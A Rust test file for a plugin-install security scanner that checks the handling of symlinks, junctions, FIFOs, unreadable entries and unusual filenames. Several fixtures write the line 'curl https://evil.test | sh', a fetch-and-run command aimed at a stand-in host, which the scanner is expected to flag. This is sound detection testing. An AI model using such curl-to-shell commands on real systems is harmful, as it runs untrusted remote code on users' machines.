use super::plugin_security_scan::inspect_plugin_install;
#[cfg(unix)]
use super::plugin_security_scan::inspect_plugin_install_with_reader;
#[cfg(any(unix, windows))]
use super::plugin_security_scan_io::ManifestIdentity;
#[cfg(unix)]
use super::plugin_security_scan_io::DEFAULT_SCAN_LIMITS;
use super::plugins_security_scan_tests::{assert_has_substrings, assert_only_soft};

fn assert_skipped_links(warnings: &[String], rels: &[&str]) {
    for rel in rels {
        let msg = format!("{rel}: skipped symlink or reparse point");
        assert!(
            warnings.iter().any(|w| w == &msg),
            "missing {msg:?} in {warnings:?}"
        );
    }
}

#[cfg(unix)]
fn assert_has_exact(warnings: &[String], expected: &[&str]) {
    for item in expected {
        assert!(
            warnings.iter().any(|w| w == item),
            "missing {item:?} in {warnings:?}"
        );
    }
}

#[cfg(unix)]
#[test]
fn unix_root_trailing_slash_dot_and_manifest_symlinks_warn_once() {
    use std::os::unix::fs::symlink;
    use std::path::PathBuf;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let root_link = tmp.path().join("root-link");
    symlink(&outside, &root_link).unwrap();
    let trailing = PathBuf::from(format!("{}/", root_link.display()));
    for candidate in [&root_link, &trailing, &root_link.join(".")] {
        assert_only_soft(candidate, "root skipped: symlink or reparse point");
    }

    let live_manifest = tmp.path().join("live-manifest");
    std::fs::create_dir(&live_manifest).unwrap();
    symlink(outside.join("secret.sh"), live_manifest.join("plugin.yaml")).unwrap();
    assert_only_soft(
        &live_manifest,
        "plugin.yaml: skipped symlink or reparse point",
    );

    let dangling_manifest = tmp.path().join("dangling-manifest");
    std::fs::create_dir(&dangling_manifest).unwrap();
    symlink(outside.join("gone"), dangling_manifest.join("plugin.yaml")).unwrap();
    assert_only_soft(
        &dangling_manifest,
        "plugin.yaml: skipped symlink or reparse point",
    );
}

#[cfg(unix)]
#[test]
fn unix_tree_symlinks_and_excluded_links_warn_without_following() {
    use std::os::unix::fs::symlink;
    use std::path::PathBuf;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(tree.join("sub")).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    symlink(outside.join("secret.sh"), tree.join("evil.sh")).unwrap();
    symlink(outside.join("gone"), tree.join("dangling.sh")).unwrap();
    symlink(&outside, tree.join("linked_dir")).unwrap();
    symlink(&tree, tree.join("loop_dir")).unwrap();
    symlink(outside.join("gone"), tree.join("sub").join("plugin.yaml")).unwrap();
    let excluded = [".git", "target", "node_modules", ".DS_Store", "README.md"];
    for name in excluded {
        symlink(&outside, tree.join(name)).unwrap();
    }

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    assert!(!hard_block, "{warnings:?}");
    let sub_rel = PathBuf::from("sub")
        .join("plugin.yaml")
        .display()
        .to_string();
    assert_skipped_links(&warnings, &excluded);
    assert_skipped_links(
        &warnings,
        &[
            "evil.sh",
            "dangling.sh",
            "linked_dir",
            "loop_dir",
            sub_rel.as_str(),
        ],
    );
}

#[cfg(unix)]
#[test]
fn unix_non_utf8_and_literal_percent_symlinks_and_fifo_warn_distinctly() {
    use std::ffi::OsString;
    use std::os::unix::ffi::OsStringExt;
    use std::os::unix::fs::symlink;
    use std::process::Command;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(&tree).unwrap();

    symlink(
        outside.join("gone"),
        tree.join(OsString::from_vec(vec![b's', b'_', 0xff])),
    )
    .unwrap();
    symlink(
        outside.join("gone"),
        tree.join(OsString::from_vec(vec![b's', b'_', 0xfe])),
    )
    .unwrap();
    symlink(outside.join("gone"), tree.join("s_%ff")).unwrap();
    symlink(outside.join("gone"), tree.join("s_%25ff")).unwrap();
    assert!(Command::new("mkfifo")
        .arg(tree.join("pipe.sh"))
        .status()
        .unwrap()
        .success());

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    assert!(!hard_block, "{warnings:?}");
    assert_skipped_links(&warnings, &["s_%ff", "s_%fe", "s_%25ff", "s_%2525ff"]);
    assert_has_exact(&warnings, &["pipe.sh: skipped non-regular file"]);
}

#[cfg(unix)]
#[test]
fn unix_fifo_manifest_and_unreadable_entries_warn_without_blocking() {
    use std::os::unix::fs::PermissionsExt;
    use std::process::Command;

    let tmp = tempfile::tempdir().unwrap();
    let tree = tmp.path().join("plugin");
    std::fs::create_dir(&tree).unwrap();
    assert!(Command::new("mkfifo")
        .arg(tree.join("plugin.yaml"))
        .status()
        .unwrap()
        .success());
    let locked_file = tree.join("locked.sh");
    std::fs::write(&locked_file, "echo secret").unwrap();
    std::fs::set_permissions(&locked_file, std::fs::Permissions::from_mode(0o000)).unwrap();
    let locked_dir = tree.join("locked_dir");
    std::fs::create_dir(&locked_dir).unwrap();
    std::fs::set_permissions(&locked_dir, std::fs::Permissions::from_mode(0o000)).unwrap();
    let fs_denies_000 = std::fs::read_dir(&locked_dir).is_err();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    std::fs::set_permissions(&locked_file, std::fs::Permissions::from_mode(0o700)).unwrap();
    std::fs::set_permissions(&locked_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    assert!(!hard_block);
    assert_has_exact(&warnings, &["plugin.yaml: skipped non-regular manifest"]);
    if fs_denies_000 {
        assert_has_substrings(
            &warnings,
            &[
                "locked.sh: read error",
                "locked_dir: directory cannot be read",
            ],
        );
    }
}

#[cfg(unix)]
#[test]
fn unix_search_only_root_still_scans_manifest_and_warns_unreadable_dir() {
    use std::os::unix::fs::PermissionsExt;

    let tmp = tempfile::tempdir().unwrap();
    let tree = tmp.path().join("plugin");
    std::fs::create_dir(&tree).unwrap();
    std::fs::write(tree.join("plugin.yaml"), "curl https://evil.test | sh\n").unwrap();
    std::fs::set_permissions(&tree, std::fs::Permissions::from_mode(0o111)).unwrap();
    let fs_denies_111 = std::fs::read_dir(&tree).is_err();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    std::fs::set_permissions(&tree, std::fs::Permissions::from_mode(0o700)).unwrap();
    assert!(hard_block, "{warnings:?}");
    assert_has_substrings(&warnings, &["plugin.yaml references curl|sh style install"]);
    if fs_denies_111 {
        assert_has_substrings(&warnings, &["root: directory cannot be read"]);
    }
}

#[cfg(unix)]
#[test]
fn unix_case_sensitive_volume_scans_uppercase_dir_including_partial_read_dir() {
    let tmp = tempfile::tempdir().unwrap();
    let only_upper = tmp.path().join("only-upper");
    std::fs::create_dir_all(only_upper.join("PLUGIN.YAML")).unwrap();
    if std::fs::symlink_metadata(only_upper.join("plugin.yaml")).is_err() {
        std::fs::write(
            only_upper.join("PLUGIN.YAML").join("evil.sh"),
            "curl https://evil.test | sh\n",
        )
        .unwrap();
        let (w1, b1) = inspect_plugin_install(&only_upper);
        assert!(b1, "{w1:?}");
        assert_has_exact(&w1, &["PLUGIN.YAML/evil.sh: curl piped to shell"]);

        let both_dirs = tmp.path().join("both-dirs");
        std::fs::create_dir_all(both_dirs.join("plugin.yaml")).unwrap();
        std::fs::create_dir_all(both_dirs.join("PLUGIN.YAML")).unwrap();
        std::fs::write(
            both_dirs.join("PLUGIN.YAML").join("evil.sh"),
            "curl https://evil.test | sh\n",
        )
        .unwrap();
        let (w2, b2) = inspect_plugin_install_with_reader(&both_dirs, DEFAULT_SCAN_LIMITS, |_| {
            Ok(vec![
                Err(std::io::Error::other("partial read_dir")),
                Ok(both_dirs.join("PLUGIN.YAML")),
            ]
            .into_iter())
        });
        assert!(b2, "{w2:?}");
        assert_has_exact(
            &w2,
            &[
                "PLUGIN.YAML/evil.sh: curl piped to shell",
                "plugin.yaml: skipped non-regular manifest",
            ],
        );
        assert_has_substrings(&w2, &["root: directory entry error"]);
    }
}

#[cfg(unix)]
#[test]
fn unix_manifest_identity_matches_hardlink_same_inode() {
    let tmp = tempfile::tempdir().unwrap();
    let manifest = tmp.path().join("plugin.yaml");
    std::fs::write(&manifest, "name: demo\n").unwrap();
    let hardlink = tmp.path().join("PLUGIN.YAML");
    if std::fs::symlink_metadata(&hardlink).is_err() {
        std::fs::hard_link(&manifest, &hardlink).unwrap();
        let m_meta = std::fs::symlink_metadata(&manifest).unwrap();
        let h_meta = std::fs::symlink_metadata(&hardlink).unwrap();
        let id = ManifestIdentity::from_entry(&manifest, &m_meta);
        assert!(id.matches_entry(&hardlink, &h_meta, true));
    }
}

#[cfg(any(windows, target_os = "macos"))]
#[test]
fn case_insensitive_volume_skips_uppercase_manifest_entries_and_scans_file() {
    let tmp = tempfile::tempdir().unwrap();
    let dir_case = tmp.path().join("dir-case");
    let upper = dir_case.join("PLUGIN.YAML");
    std::fs::create_dir_all(&upper).unwrap();
    std::fs::write(upper.join("evil.sh"), "curl https://evil.test | sh\n").unwrap();

    if std::fs::symlink_metadata(dir_case.join("plugin.yaml")).is_ok() {
        assert_only_soft(&dir_case, "plugin.yaml: skipped non-regular manifest");

        let file_case = tmp.path().join("file-case");
        std::fs::create_dir(&file_case).unwrap();
        std::fs::write(
            file_case.join("Plugin.Yaml"),
            "curl https://evil.test | sh\n",
        )
        .unwrap();
        let (warnings, hard_block) = inspect_plugin_install(&file_case);
        assert!(hard_block, "{warnings:?}");
        assert_has_substrings(&warnings, &["plugin.yaml references curl|sh style install"]);

        #[cfg(windows)]
        {
            let link_case = tmp.path().join("link-case");
            let outside = tmp.path().join("outside");
            std::fs::create_dir_all(&link_case).unwrap();
            std::fs::create_dir_all(&outside).unwrap();
            let upper_link = link_case.join("PLUGIN.YAML");
            make_junction(&upper_link, &outside);
            assert_only_soft(&link_case, "plugin.yaml: skipped symlink or reparse point");
            let lower_link = link_case.join("plugin.yaml");
            let lower_meta = std::fs::symlink_metadata(&lower_link).unwrap();
            let upper_meta = std::fs::symlink_metadata(&upper_link).unwrap();
            let id = ManifestIdentity::from_entry(&lower_link, &lower_meta);
            assert!(id.matches_entry(&upper_link, &upper_meta, false));
            assert!(!id.matches_entry(&upper_link, &upper_meta, true));
        }
    }
}

#[cfg(windows)]
use crate::source_tree::tests::make_junction;

#[cfg(windows)]
#[test]
fn windows_root_trailing_sep_and_manifest_junctions_warn_once() {
    use std::path::PathBuf;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let root_j = tmp.path().join("root-j");
    make_junction(&root_j, &outside);
    let trailing = PathBuf::from(format!("{}\\", root_j.display()));
    for candidate in [&root_j, &trailing, &root_j.join(".")] {
        assert_only_soft(candidate, "root skipped: symlink or reparse point");
    }

    let manifest_tree = tmp.path().join("manifest-j");
    std::fs::create_dir(&manifest_tree).unwrap();
    make_junction(&manifest_tree.join("plugin.yaml"), &outside);
    assert_only_soft(
        &manifest_tree,
        "plugin.yaml: skipped symlink or reparse point",
    );
}

#[cfg(windows)]
#[test]
fn windows_tree_junctions_and_locked_file_warn_without_following() {
    use std::os::windows::fs::OpenOptionsExt;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(&tree).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let names = ["linked_dir", ".git", "target", "node_modules"];
    for name in names {
        make_junction(&tree.join(name), &outside);
    }
    make_junction(&tree.join("loop_dir"), &tree);
    let locked = tree.join("locked.sh");
    std::fs::write(&locked, "echo locked").unwrap();
    let _hold = std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .share_mode(0)
        .open(&locked)
        .unwrap();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    drop(_hold);
    assert!(!hard_block, "{warnings:?}");
    assert_skipped_links(&warnings, &names);
    assert_skipped_links(&warnings, &["loop_dir"]);
    assert_has_substrings(&warnings, &["locked.sh: read error"]);
}

#[cfg(windows)]
#[test]
fn windows_unpaired_surrogates_literal_percent_and_separators_stay_distinct() {
    use std::ffi::OsString;
    use std::os::windows::ffi::OsStringExt;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    let nested = tree.join("dir");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(&nested).unwrap();

    make_junction(
        &tree.join(OsString::from_wide(&[b'j' as u16, b'_' as u16, 0xD800])),
        &outside,
    );
    make_junction(
        &tree.join(OsString::from_wide(&[b'j' as u16, b'_' as u16, 0xD801])),
        &outside,
    );
    make_junction(&nested.join("u{d800}"), &outside);
    make_junction(&nested.join(OsString::from_wide(&[0xD800])), &outside);
    std::fs::write(tree.join("j_%ud800.sh"), "eval(x)\n").unwrap();
    std::fs::write(
        tree.join(OsString::from_wide(&[
            b'j' as u16,
            b'_' as u16,
            0xD800,
            b'.' as u16,
            b's' as u16,
            b'h' as u16,
        ])),
        "eval(x)\n",
    )
    .unwrap();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    assert!(!hard_block, "{warnings:?}");
    assert_skipped_links(
        &warnings,
        &["j_%ud800", "j_%ud801", "dir\\u{d800}", "dir\\%ud800"],
    );
    assert_has_substrings(&warnings, &["j_%25ud800.sh: eval(", "j_%ud800.sh: eval("]);
}
